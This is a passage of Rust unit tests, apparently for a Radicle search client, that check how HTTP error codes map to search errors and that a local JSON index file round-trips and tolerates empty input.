        let status = |code| ureq::Error::Status(code, ureq::Response::new(code, "x", "").unwrap());
        let host = "search.radicle.xyz";
        assert!(matches!(
            search_error(host, status(503)),
            SearchError::Down(_)
        ));
        assert!(matches!(
            search_error(host, status(500)),
            SearchError::Down(_)
        ));
        assert!(matches!(
            search_error(host, status(400)),
            SearchError::Failed(_)
        ));
        assert!(matches!(
            search_error(host, status(429)),
            SearchError::Failed(_)
        ));
    }

    #[test]
    fn index_file_round_trips_and_keeps_rad_meta_nodes() {
        let raw = r#"{"entries":{},"nodes":{"z6Mk":{"alias":"seed","did":"did:key:z6Mk"}}}"#;
        let index: LocalIndex = serde_json::from_str(raw).unwrap();
        let written = serde_json::to_string(&index).unwrap();
        assert!(written.contains("did:key:z6Mk"));
        // A file without entries, or an empty one, is an empty index.
        let index: LocalIndex = serde_json::from_str(r#"{"nodes":{}}"#).unwrap();
        assert!(index.entries.is_empty());
        let dir = temp_dir("empty");
        let path = dir.join(INDEX_FILE);
        fs::write(&path, "  \n").unwrap();
        let (index, warning) = LocalIndex::open(&path);
        assert!(index.entries.is_empty() && warning.is_none());
        assert!(!sibling(&path, ".bad").exists());
        fs::remove_dir_all(dir).ok();
    }
}
